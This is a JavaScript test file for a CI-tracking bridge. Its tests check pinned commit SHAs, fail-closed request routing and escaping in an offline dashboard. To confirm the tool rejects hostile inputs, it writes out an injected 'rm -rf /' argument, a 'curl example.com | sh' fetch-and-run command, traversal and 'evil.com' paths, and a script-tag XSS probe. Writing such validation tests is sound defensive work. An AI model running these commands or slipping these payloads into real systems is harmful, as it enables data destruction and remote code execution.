import test from 'node:test';
import assert from 'node:assert/strict';
import {TRACKS,TRACK_IDS,getTrack,PROTECTED_PRS} from './registry.mjs';
import {evaluateTrack,buildSnapshot,planTask,renderDashboard} from './bridge.mjs';

const HEAD='a'.repeat(40),OLD='b'.repeat(40);
const pr=t=>({number:t.pr,head:{sha:t.expectedHead||HEAD,ref:t.branch},
  base:{ref:t.base},state:'open',draft:true,merged_at:null});
const runs=t=>t.workflows.map((name,i)=>({name,id:1000+i,status:'completed',
  conclusion:'success',head_sha:t.expectedHead||HEAD,head_branch:t.branch,event:'pull_request',
  html_url:'https://github.com/tggm803sc/tggm/actions/runs/'+(1000+i)}));
const input=t=>({id:t.id,pr:pr(t),runs:runs(t),contractPresent:true});
test('five PR tracks are registered once, with TV stacked on the menu fix',()=>{
  assert.deepEqual(TRACK_IDS,['connect','native','fish','review','tv']);
  assert.equal(new Set(TRACKS.map(t=>t.pr)).size,5);
  assert.equal(getTrack('tv').pr,606);
  assert.equal(getTrack('tv').base,'codex/tv-menu-city-teardown');
  assert.equal(getTrack('tv').expectedHead,'6d8919b940ead1735b3759cc0739f51c05be6bc9');
  assert.deepEqual(PROTECTED_PRS,[522,531,537]);
  assert.throws(()=>getTrack('other'),/unknown_track/);
});
test('current SHA, exact branch and exact event are required for green CI',()=>{
  const t=getTrack('connect'),value=evaluateTrack(t,pr(t),runs(t),true);
  assert.equal(value.passed,1);
  assert.equal(value.failed,0);
  assert.equal(value.status,'ci-green');
  assert.equal(value.activated,false);
  assert.equal(value.checks.length,1);
  assert.ok(value.ownerGate.includes('human'));
});
test('pinned tracks reject green CI after either draft head moves',()=>{
  for(const id of ['connect','tv']){
    const track=getTrack(id);
    const changed={...pr(track),head:{sha:OLD,ref:track.branch}};
    const green=runs(track).map(run=>({...run,head_sha:OLD}));
    const result=evaluateTrack(track,changed,green,true);
    assert.equal(result.status,'drift',id);
    assert.equal(result.passed,0,id);
  }
});
test('missing workflow remains pending, never silently green',()=>{
  const t=getTrack('native'),v=evaluateTrack(t,pr(t),runs(t).slice(0,3),true);
  assert.equal(v.status,'waiting');assert.equal(v.passed,3);assert.equal(v.pending,2);
});
test('a failed exact-head workflow is a blocker, not a passing suite',()=>{
  const t=getTrack('review'),r=runs(t);
  r[0].conclusion='failure';
  const v=evaluateTrack(t,pr(t),r,true);
  assert.equal(v.status,'failing');assert.equal(v.failed,1);assert.equal(v.passed,4);
});
test('old successful SHA, wrong branch, and wrong event are excluded',()=>{
  const t=getTrack('fish'),r=runs(t);
  r[0].head_sha=OLD;
  r[1].head_branch='main';
  r[2].event='push';
  const v=evaluateTrack(t,pr(t),r,true);
  assert.equal(v.passed,6);
  assert.equal(v.pending,3);
  assert.equal(v.status,'waiting');
});
test('most recent attempt takes precedence over older green workflow',()=>{
  const t=getTrack('tv'),r=runs(t);
  r.push({...r[0],id:9999,status:'in_progress',conclusion:null});
  const v=evaluateTrack(t,pr(t),r,true);
  assert.equal(v.passed,3);assert.equal(v.pending,1);
});
test('PR branch drift, base changes, merge, or ready-for-review fail closed',()=>{
  const t=getTrack('tv');
  for(const delta of [
    {number:595},{draft:false},{state:'closed'},{merged_at:'2026-12-01T00:00:00Z'},
    {head:{sha:HEAD,ref:'main'}},{base:{ref:'main'}}
  ]){
    const v=evaluateTrack(t,{...pr(t),...delta},runs(t),true);
    assert.equal(v.status,'drift');
    assert.equal(v.activated,false);
  }
});
test('missing source contract blocks even if all workflows are green',()=>{
  const t=getTrack('connect');
  const v=evaluateTrack(t,pr(t),runs(t),false);
  assert.equal(v.status,'contract-missing');
  assert.equal(v.sourceAvailable,false);
});
test('summary connects all 24 checks without claiming activation',()=>{
  const snap=buildSnapshot(TRACKS.map(input),'2026-12-13T23:00:00Z');
  assert.equal(snap.summary.total,24);
  assert.equal(snap.summary.passed,24);
  assert.equal(snap.summary.active,0);
  assert.equal(snap.summary.ciGreen,5);
  assert.equal(snap.handoffs.length,4);
  assert.equal(snap.tracks.find(x=>x.id==='tv').base,
    'codex/tv-menu-city-teardown');
});
test('snapshot rejects absent or invented PR evidence',()=>{
  assert.throws(()=>buildSnapshot([]),/incomplete_evidence/);
  const sample=TRACKS.map(input);
  sample[0]=null;
  assert.throws(()=>buildSnapshot(sample),/missing_track/);
});
test('workflow routing exposes read-only native preview, never PR creation',()=>{
  const p=planTask({operation:'native-preview',issueNumber:421,agent:'forge'});
  assert.equal(p.pr,592);assert.equal(p.workflowFile,'tgg-native-coding-agents.yml');
  assert.equal(p.inputs.create_draft_pr,false);
  assert.equal(p.dispatchPerformed,false);assert.equal(p.requiresActivation,true);
  assert.throws(()=>planTask({operation:'native-preview',issueNumber:1,agent:'root'}),
    /invalid_agent_preview/);
  assert.throws(()=>planTask({operation:'native-preview',issueNumber:'1; rm -rf /',agent:'forge'}),
    /invalid_agent_preview/);
});
test('fish preview restricts destinations and relative paths',()=>{
  const p=planTask({operation:'fish-inspect',site:'mdn',path:'JavaScript'});
  assert.deepEqual(p.inputs,{site:'mdn',mode:'inspect',page_path:'JavaScript',compare_path:''});
  for(const site of ['localhost','127.0.0.1','http://example.com','other'])
    assert.throws(()=>planTask({operation:'fish-inspect',site,path:''}),/unapproved_site/);
  for(const path of ['https://evil.com','../private','a//b','x?token=secret','/etc'])
    assert.throws(()=>planTask({operation:'fish-inspect',site:'example',path}),/unsafe_site_path/);
});
test('review routing accepts only the five existing tracked PR numbers',()=>{
  assert.equal(planTask({operation:'review-report',prNumber:getTrack('connect').pr}).target,'review');
  for(const n of [522,531,537,588,1,0,99999])
    assert.throws(()=>planTask({operation:'review-report',prNumber:n}),/unapproved_pr/);
});
test('unapproved operations and injected request keys fail closed',()=>{
  assert.throws(()=>planTask({operation:'merge'}),/unsupported_operation/);
  assert.throws(()=>planTask({operation:'deploy'}),/unsupported_operation/);
  assert.throws(()=>planTask({operation:'status',command:'curl example.com | sh'}),
    /invalid_request/);
  assert.equal(planTask({operation:'connect-status'}).inputs.endpoint,'/health');
  const tv=planTask({operation:'tv-evidence'});
  assert.equal(tv.pr,606);
  assert.deepEqual(tv.inputs,{prNumber:606});
  assert.equal(planTask({operation:'review-report',prNumber:606}).inputs.prNumber,606);
});
test('dashboard is offline, escaped, and never represents CI as production deployment',()=>{
  const snap=buildSnapshot(TRACKS.map(input),'2026-12-13T23:00:00Z');
  snap.tracks[0].head='<script>alert(1)</script>';
  const html=renderDashboard(snap);
  assert.ok(html.includes('&lt;script&gt;'));
  assert.ok(!html.includes('<script>alert'));
  assert.ok(html.includes('No services activated'));
  assert.ok(html.includes('Safe Recovery')===false);
  assert.ok(html.includes('owner authorization'));
});
